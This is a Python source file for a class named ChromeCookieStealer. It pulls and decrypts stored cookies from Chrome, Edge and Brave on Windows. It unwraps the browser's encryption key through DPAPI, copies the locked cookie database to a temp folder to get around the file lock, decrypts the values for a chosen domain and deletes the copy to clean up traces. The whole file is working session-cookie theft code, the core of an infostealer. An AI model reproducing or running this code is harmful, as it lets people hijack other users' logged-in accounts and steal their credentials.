import os
import json
import base64
import sqlite3
import shutil
import tempfile
from Cryptodome.Cipher import AES
import win32crypt

class ChromeCookieStealer:
    def __init__(self):
        self.appdata = os.environ.get('LOCALAPPDATA', '')
        # Supported Chromium browsers paths
        self.browsers = {
            'Chrome': os.path.join(self.appdata, 'Google', 'Chrome', 'User Data'),
            'Edge': os.path.join(self.appdata, 'Microsoft', 'Edge', 'User Data'),
            'Brave': os.path.join(self.appdata, 'BraveSoftware', 'Brave-Browser', 'User Data')
        }

    def _get_encryption_key(self, browser_path):
        local_state_path = os.path.join(browser_path, "Local State")
        if not os.path.exists(local_state_path):
            print(f"[Cookie Extractor Debug] Local State not found: {local_state_path}")
            return None
        with open(local_state_path, "r", encoding="utf-8") as f:
            local_state = f.read()
            local_state = json.loads(local_state)

        # Chrome encryption key
        key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
        key = key[5:]  # Remove the "DPAPI" prefix
        
        # Windows DPAPI decryption to get the real AES key
        return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]

    def _decrypt_cookie(self, encrypted_value, key):
        try:
            # v10 means it uses AES-GCM
            if encrypted_value.startswith(b'v10') or encrypted_value.startswith(b'v11'):
                nonce = encrypted_value[3:15]
                ciphertext = encrypted_value[15:-16]
                tag = encrypted_value[-16:]
                cipher = AES.new(key, AES.MODE_GCM, nonce)
                decrypted = cipher.decrypt_and_verify(ciphertext, tag)
                return decrypted.decode('utf-8')
            # Fallback for old DPAPI format
            elif encrypted_value.startswith(b'\x01\x00\x00\x00\xd0\x8c\x9d\xdf'):
                decrypted = win32crypt.CryptUnprotectData(encrypted_value, None, None, None, 0)[1]
                return decrypted.decode('utf-8')
        except Exception:
            return ""
        return ""

    def get_cookies_for_domain(self, target_domain):
        """Extract cookies matching a specific domain across all installed browsers."""
        all_cookies = []
        
        for name, path in self.browsers.items():
            if not os.path.exists(path):
                print(f"[Cookie Extractor Debug] {name} path does not exist: {path}")
                continue
                
            key = self._get_encryption_key(path)
            if not key:
                print(f"[Cookie Extractor Debug] Failed to get encryption key for {name}")
                continue

            db_path = os.path.join(path, 'Default', 'Network', 'Cookies')
            if not os.path.exists(db_path):
                print(f"[Cookie Extractor Debug] Default/Network/Cookies not found for {name}")
                # Older chrome versions might have it here
                db_path = os.path.join(path, 'Default', 'Cookies')
                if not os.path.exists(db_path):
                    print(f"[Cookie Extractor Debug] Default/Cookies not found for {name} either")
                    continue
                    
            print(f"[Cookie Extractor] Scanning {name} database... (Path: {db_path})")
            # 🔴 FILE LOCK BYPASS 🔴
            # The database is locked by the browser. We copy it to TEMP to read it safely.
            temp_db = os.path.join(tempfile.gettempdir(), f"{name}_Cookies.sqlite")
            try:
                shutil.copy2(db_path, temp_db)
            except Exception as e:
                print(f"[Cookie Extractor Debug] Failed to copy {name} DB: {e}")
                continue # Could not copy
                
            try:
                # Connect to the cloned, unlocked database
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                # Fetch cookies matching domain (including subdomains like .localhost or just localhost)
                query = "SELECT name, value, encrypted_value, host_key FROM cookies"
                cursor.execute(query)
                
                debug_domains = set() # NEW DEBUG
                
                for row in cursor.fetchall():
                    c_name, c_value, c_encrypted, c_host = row
                    debug_domains.add(c_host) # NEW DEBUG
                    
                    # Fuzzy match the domain (e.g. host_key='localhost' matches target_domain='localhost')
                    if target_domain in c_host or c_host in target_domain:
                        if c_value:
                            value = c_value
                        else:
                            value = self._decrypt_cookie(c_encrypted, key)
                            
                        if value:
                            all_cookies.append(f"{c_name}={value}")
                            
                print(f"[Cookie Extractor Debug] {name} found {len(debug_domains)} unique domains. Sample: {list(debug_domains)[:10]}...")
                            
            except Exception as e:
                print(f"[Cookie Extractor Debug] SQLite error on {name}: {e}")
            finally:
                try:
                    conn.close()
                    os.remove(temp_db) # Clean up traces
                except:
                    pass
                    
        return "; ".join(all_cookies)

if __name__ == '__main__':
    # Local quick test
    stealer = ChromeCookieStealer()
    print("Test extract local localhost cookies:")
    print(stealer.get_cookies_for_domain("localhost"))
